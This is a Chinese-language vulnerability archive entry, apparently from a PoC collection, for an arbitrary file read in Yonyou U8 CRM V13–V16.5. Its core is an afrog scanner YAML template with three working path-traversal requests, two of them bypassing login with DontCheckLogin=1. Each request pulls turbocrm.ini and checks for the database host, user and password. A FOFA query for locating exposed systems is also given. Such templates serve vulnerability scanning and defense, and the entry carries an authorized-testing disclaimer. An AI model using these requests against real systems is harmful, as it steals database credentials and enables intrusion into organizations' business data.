---
title: 'yonyou-u8-crm-fileread: 用友U8 CRM V13-V16.5系统任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U8 CRM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-crm-fileread.yaml
biupoc_url: https://poc.biu.life/ti/6fAmnj35TxEDmLPhMeVnLXj6bT33H9Xn5dbhG1TPkC8k_D5iUSlse1hFx5x1ZTNPxuwvTy3DnTmSBfLU8s4dYmbZU93NLxdQZ1IKwo9oYNBV-HPk9c5S-Z1dUk-pGoNioQ
references:
- https://blog.csdn.net/WuYSec/article/details/139678928
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fdownloadfile.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1801481848279441410
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-27592
- https://www.cnblogs.com/pursue-security/p/17685217.html
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20U8%20CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20getemaildata.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8Bcrm%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86help.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2723777.html
- https://www.cnblogs.com/janepeak/p/18370395
---

# yonyou-u8-crm-fileread: 用友U8 CRM V13-V16.5系统任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6fAmnj35TxEDmLPhMeVnLXj6bT33H9Xn5dbhG1TPkC8k_D5iUSlse1hFx5x1ZTNPxuwvTy3DnTmSBfLU8s4dYmbZU93NLxdQZ1IKwo9oYNBV-HPk9c5S-Z1dUk-pGoNioQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U8 CRM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: body="用友U8CRM"

## PoC

```yaml
id: yonyou-u8-crm-fileread

info:
  name: 用友U8 CRM V13-V16.5系统任意文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: body="用友U8CRM"
  tags: yonyou,u8,crm,fileread
  created: 2024/06/18

rules:
  r0:
    request:
      method: GET
      path: /pub/help2.php?key=/../../tsvr/turbocrm.ini
    expression: response.status == 200 && response.body.bcontains(b'DBServer=') && response.body.bcontains(b'DBName=') && response.body.bcontains(b'DBUser=') && response.body.bcontains(b'DBPswd=')
  r1:
    request:
      method: GET
      path: /ajax/getemaildata.php?DontCheckLogin=1&filePath=../../../tsvr/turbocrm.ini
    expression: response.status == 200 && response.body.bcontains(b'DBServer=') && response.body.bcontains(b'DBName=') && response.body.bcontains(b'DBUser=') && response.body.bcontains(b'DBPswd=')
  r2:
    request:
      method: GET
      path: /pub/downloadfile.php?DontCheckLogin=1&url=/datacache/../../../tsvr/turbocrm.ini
    expression: response.status == 200 && response.body.bcontains(b'DBServer=') && response.body.bcontains(b'DBName=') && response.body.bcontains(b'DBUser=') && response.body.bcontains(b'DBPswd=')
expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_yonyou-u8-crm-fileread-用友u8-crm-v13-v16-5系统任意文件读取.yaml`](../../pocs/2025/2025_yonyou-u8-crm-fileread-用友u8-crm-v13-v16-5系统任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-crm-fileread.yaml
- https://blog.csdn.net/WuYSec/article/details/139678928
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fdownloadfile.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1801481848279441410
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-27592
- https://www.cnblogs.com/pursue-security/p/17685217.html
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20U8%20CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20getemaildata.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8Bcrm%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86help.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2723777.html
- https://www.cnblogs.com/janepeak/p/18370395
